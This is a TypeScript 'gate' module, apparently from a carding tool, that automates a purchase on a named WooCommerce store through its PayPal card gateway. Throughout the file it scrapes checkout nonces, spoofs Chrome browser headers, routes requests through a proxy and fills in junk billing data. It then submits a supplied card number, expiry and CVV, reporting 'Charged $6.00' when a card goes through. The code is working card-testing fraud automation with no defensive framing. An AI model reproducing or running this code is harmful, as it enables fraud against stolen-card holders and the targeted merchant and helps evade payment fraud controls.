import { load } from "cheerio";
import type { GateModule } from "@/models/gate";
import { classifyPayload, responses } from "@/gates/paypal/responses";

const site = "https://www.jfjeasypro.com";
const productUrl = `${site}/product/blue-cloth/`;
const checkoutUrl = `${site}/checkout/`;
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";

type CookieJar = Map<string, string>;

function mergeCookies(jar: CookieJar, headers: Headers): void {
  const raw = headers.getSetCookie ? headers.getSetCookie() : [];
  const values =
    raw.length > 0
      ? raw
      : headers.get("set-cookie")
        ? [headers.get("set-cookie") as string]
        : [];
  for (const value of values) {
    const pair = value.split(";")[0]?.trim();
    if (!pair) continue;
    const eq = pair.indexOf("=");
    if (eq <= 0) continue;
    const name = pair.slice(0, eq);
    const cookieValue = pair.slice(eq + 1);
    if (!cookieValue || cookieValue === "deleted") {
      jar.delete(name);
      continue;
    }
    jar.set(name, cookieValue);
  }
}

function cookieHeader(jar: CookieJar): string {
  return [...jar.entries()].map(([k, v]) => `${k}=${v}`).join("; ");
}

function browserHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    pragma: "no-cache",
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "user-agent": userAgent,
    ...extra,
  };
}

function extractNonce(html: string, key: string): string {
  const pattern = new RegExp(`"${key}":\\{"endpoint":"[^"]+","nonce":"([^"]+)"`);
  return html.match(pattern)?.[1] ?? "";
}

export const gate: GateModule = {
  command: "ppj",
  category: "charge",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const jar: CookieJar = new Map();
    const proxyUrl = parsedProxy?.url;

    const proxiedFetch = async (input: string, init: RequestInit = {}): Promise<Response> => {
      if (!proxyUrl) {
        return nativeFetch(input, init);
      }
      const request = new Request(input, init);
      (request as unknown as Record<string, unknown>).proxy = proxyUrl;
      return nativeFetch(request);
    };

    try {
      const productResponse = await proxiedFetch(productUrl, {
        headers: browserHeaders(),
        redirect: "follow",
      });
      mergeCookies(jar, productResponse.headers);
      const productHtml = await productResponse.text();
      const addToCart =
        productHtml.match(/name="add-to-cart"[^>]*value="([^"]+)"/)?.[1] ?? "";
      if (!addToCart) {
        return responses.error("Product unavailable");
      }

      const boundary = "----WebKitFormBoundarymnF3Cz98zOvnm486";
      const multipart =
        `------WebKitFormBoundarymnF3Cz98zOvnm486\r\nContent-Disposition: form-data; name="quantity"\r\n\r\n1\r\n` +
        `------WebKitFormBoundarymnF3Cz98zOvnm486\r\nContent-Disposition: form-data; name="add-to-cart"\r\n\r\n${addToCart}\r\n` +
        `------WebKitFormBoundarymnF3Cz98zOvnm486--\r\n`;

      const addResponse = await proxiedFetch(productUrl, {
        method: "POST",
        headers: browserHeaders({
          "content-type": `multipart/form-data; boundary=${boundary}`,
          origin: site,
          referer: productUrl,
          cookie: cookieHeader(jar),
        }),
        body: multipart,
        redirect: "follow",
      });
      mergeCookies(jar, addResponse.headers);
      await addResponse.text();

      const checkoutResponse = await proxiedFetch(checkoutUrl, {
        headers: browserHeaders({
          referer: productUrl,
          cookie: cookieHeader(jar),
          "upgrade-insecure-requests": "1",
        }),
        redirect: "follow",
      });
      mergeCookies(jar, checkoutResponse.headers);
      const checkoutHtml = await checkoutResponse.text();
      if (checkoutResponse.status >= 400) {
        return responses.error("Checkout page unavailable");
      }

      const processNonce =
        checkoutHtml.match(
          /name="woocommerce-process-checkout-nonce"[^>]*value="([^"]+)"/,
        )?.[1] ?? "";
      const createNonce = extractNonce(checkoutHtml, "create_order");
      const approveNonce = extractNonce(checkoutHtml, "approve_order");
      const updateNonce =
        checkoutHtml.match(/"update_order_review_nonce":"([^"]+)"/)?.[1] ?? "";
      const avataxNonce =
        checkoutHtml.match(/"address_validation_nonce":"([^"]+)"/)?.[1] ?? "";
      if (!processNonce || !createNonce || !approveNonce) {
        return responses.error("Checkout nonces missing");
      }

      if (avataxNonce) {
        const avataxForm = new URLSearchParams();
        avataxForm.set("action", "wc_avatax_validate_customer_address");
        avataxForm.set("nonce", avataxNonce);
        avataxForm.set("type", "billing");
        avataxForm.set("address_1", "hdh dkjf");
        avataxForm.set("address_2", "");
        avataxForm.set("city", "enw york");
        avataxForm.set("state", "NY");
        avataxForm.set("country", "US");
        avataxForm.set("postcode", "10081");
        const avataxResponse = await proxiedFetch(`${site}/wp-admin/admin-ajax.php`, {
          method: "POST",
          headers: browserHeaders({
            accept: "application/json, text/javascript, */*; q=0.01",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            origin: site,
            referer: checkoutUrl,
            cookie: cookieHeader(jar),
            "x-requested-with": "XMLHttpRequest",
          }),
          body: avataxForm.toString(),
        });
        mergeCookies(jar, avataxResponse.headers);
        await avataxResponse.text();
      }

      if (updateNonce) {
        const reviewForm = new URLSearchParams();
        reviewForm.set("security", updateNonce);
        reviewForm.set("payment_method", "ppcp-credit-card-gateway");
        reviewForm.set("country", "US");
        reviewForm.set("state", "NY");
        reviewForm.set("postcode", "10081-0001");
        reviewForm.set("city", "New York");
        reviewForm.set("address", "Hdh Dkjf");
        reviewForm.set("address_2", "");
        reviewForm.set("s_country", "US");
        reviewForm.set("s_state", "NY");
        reviewForm.set("s_postcode", "10081-0001");
        reviewForm.set("s_city", "New York");
        reviewForm.set("s_address", "Hdh Dkjf");
        reviewForm.set("s_address_2", "");
        reviewForm.set("has_full_address", "true");
        reviewForm.set("shipping_method[0]", "usps:11:flatrate:priority");
        const reviewResponse = await proxiedFetch(`${site}/?wc-ajax=update_order_review`, {
          method: "POST",
          headers: browserHeaders({
            accept: "*/*",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            origin: site,
            referer: checkoutUrl,
            cookie: cookieHeader(jar),
            "x-requested-with": "XMLHttpRequest",
          }),
          body: reviewForm.toString(),
        });
        mergeCookies(jar, reviewResponse.headers);
        await reviewResponse.text();
      }

      const formEncoded = new URLSearchParams();
      formEncoded.set("billing_first_name", "royo");
      formEncoded.set("billing_last_name", "almo");
      formEncoded.set("billing_company", "");
      formEncoded.set("billing_country", "US");
      formEncoded.set("billing_address_1", "Hdh Dkjf");
      formEncoded.set("billing_address_2", "");
      formEncoded.set("billing_city", "New York");
      formEncoded.set("billing_state", "NY");
      formEncoded.set("billing_postcode", "10081-0001");
      formEncoded.set("billing_phone", "+16000890771");
      formEncoded.set("billing_email", "darkcheck@indigobook.com");
      formEncoded.set("shipping_first_name", "");
      formEncoded.set("shipping_last_name", "");
      formEncoded.set("shipping_company", "");
      formEncoded.set("shipping_country", "");
      formEncoded.set("shipping_address_1", "");
      formEncoded.set("shipping_address_2", "");
      formEncoded.set("shipping_city", "");
      formEncoded.set("shipping_state", "");
      formEncoded.set("shipping_postcode", "");
      formEncoded.set("shipping_phone", "");
      formEncoded.set("order_comments", "");
      formEncoded.set("shipping_method[0]", "usps:11:flatrate:priority");
      formEncoded.set("coupon_code", "");
      formEncoded.set("payment_method", "ppcp-credit-card-gateway");
      formEncoded.set("terms", "on");
      formEncoded.set("terms-field", "1");
      formEncoded.set("woocommerce-process-checkout-nonce", processNonce);
      formEncoded.set("_wp_http_referer", "/checkout/");

      const createResponse = await proxiedFetch(`${site}/?wc-ajax=ppc-create-order`, {
        method: "POST",
        headers: browserHeaders({
          accept: "*/*",
          "content-type": "application/json",
          origin: site,
          referer: checkoutUrl,
          cookie: cookieHeader(jar),
        }),
        body: JSON.stringify({
          nonce: createNonce,
          context: "checkout",
          purchase_units: [],
          payment_method: "ppcp-credit-card-gateway",
          funding_source: "card",
          save_payment_method: false,
          form_encoded: formEncoded.toString(),
          createaccount: false,
        }),
      });
      mergeCookies(jar, createResponse.headers);
      const createText = await createResponse.text();
      let createPayload: unknown;
      try {
        createPayload = JSON.parse(createText) as unknown;
      } catch {
        return responses.error("Invalid order response");
      }
      const createRecord =
        createPayload && typeof createPayload === "object"
          ? (createPayload as Record<string, unknown>)
          : {};
      const createData =
        createRecord.data && typeof createRecord.data === "object"
          ? (createRecord.data as Record<string, unknown>)
          : {};
      const paypalOrderId =
        typeof createData.id === "string" ? createData.id : "";
      if (!paypalOrderId) {
        return classifyPayload(createPayload);
      }

      const tokenResponse = await proxiedFetch(`${site}/?wc-ajax=ppc-sdk-v6-client-token`, {
        method: "POST",
        headers: browserHeaders({
          accept: "*/*",
          "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
          origin: site,
          referer: checkoutUrl,
          cookie: cookieHeader(jar),
          "x-requested-with": "XMLHttpRequest",
        }),
        body: "",
      });
      mergeCookies(jar, tokenResponse.headers);
      const tokenText = await tokenResponse.text();
      let tokenPayload: unknown;
      try {
        tokenPayload = JSON.parse(tokenText) as unknown;
      } catch {
        return responses.error("Invalid client token response");
      }
      const tokenData =
        tokenPayload && typeof tokenPayload === "object"
          ? (tokenPayload as Record<string, unknown>).data
          : undefined;
      const clientToken =
        tokenData && typeof tokenData === "object"
          ? (tokenData as Record<string, unknown>).client_token
          : undefined;
      if (typeof clientToken !== "string" || !clientToken) {
        return responses.error("PayPal client token missing");
      }

      const expiry = `${card.year}-${String(card.month).padStart(2, "0")}`;
      const confirmResponse = await proxiedFetch(
        `https://api-m.paypal.com/v2/checkout/orders/${paypalOrderId}/confirm-payment-source`,
        {
          method: "POST",
          headers: {
            accept: "application/json",
            "accept-language": "en-US,en;q=0.9",
            authorization: `Bearer ${clientToken}`,
            "cache-control": "no-cache",
            "content-type": "application/json",
            origin: "https://www.paypal.com",
            pragma: "no-cache",
            referer: "https://www.paypal.com/",
            "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-site",
            "user-agent": userAgent,
          },
          body: JSON.stringify({
            payment_source: {
              card: {
                expiry,
                number: card.number,
                security_code: card.cvv,
              },
            },
          }),
        },
      );
      const confirmText = await confirmResponse.text();
      let confirmPayload: unknown;
      try {
        confirmPayload = JSON.parse(confirmText) as unknown;
      } catch {
        return responses.error("Invalid PayPal confirm response");
      }
      const confirmStatus =
        confirmPayload && typeof confirmPayload === "object"
          ? (confirmPayload as Record<string, unknown>).status
          : undefined;
      if (confirmStatus !== "APPROVED") {
        return classifyPayload(confirmPayload);
      }

      const approveResponse = await proxiedFetch(`${site}/?wc-ajax=ppc-approve-order`, {
        method: "POST",
        headers: browserHeaders({
          accept: "*/*",
          "content-type": "application/json",
          origin: site,
          referer: checkoutUrl,
          cookie: cookieHeader(jar),
        }),
        body: JSON.stringify({
          nonce: approveNonce,
          order_id: paypalOrderId,
          funding_source: "card",
        }),
      });
      mergeCookies(jar, approveResponse.headers);
      const approveText = await approveResponse.text();
      let approvePayload: unknown;
      try {
        approvePayload = JSON.parse(approveText) as unknown;
      } catch {
        return responses.error("Invalid approve response");
      }
      const approveSuccess =
        approvePayload && typeof approvePayload === "object"
          ? (approvePayload as Record<string, unknown>).success
          : undefined;
      if (approveSuccess !== true) {
        return classifyPayload(approvePayload);
      }

      const finalResponse = await proxiedFetch(`${site}/?wc-ajax=checkout`, {
        method: "POST",
        headers: browserHeaders({
          accept: "application/json, text/javascript, */*; q=0.01",
          "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
          origin: site,
          referer: checkoutUrl,
          cookie: cookieHeader(jar),
          "x-requested-with": "XMLHttpRequest",
        }),
        body: formEncoded.toString(),
      });
      mergeCookies(jar, finalResponse.headers);
      const finalText = await finalResponse.text();
      let finalPayload: unknown;
      try {
        finalPayload = JSON.parse(finalText) as unknown;
      } catch {
        return responses.error("Invalid checkout response");
      }
      const finalRecord =
        finalPayload && typeof finalPayload === "object"
          ? (finalPayload as Record<string, unknown>)
          : {};
      if (finalRecord.result === "success") {
        return responses.charged("Charged $6.00");
      }
      const messages = typeof finalRecord.messages === "string" ? finalRecord.messages : "";
      if (messages) {
        const $ = load(messages);
        const notices = $("li")
          .map((_, el) => $(el).text().trim())
          .get()
          .join(" ");
        if (notices) {
          return classifyPayload(notices);
        }
      }
      return classifyPayload(finalPayload);
    } catch {
      return responses.error("Gate request failed");
    }
  },
};
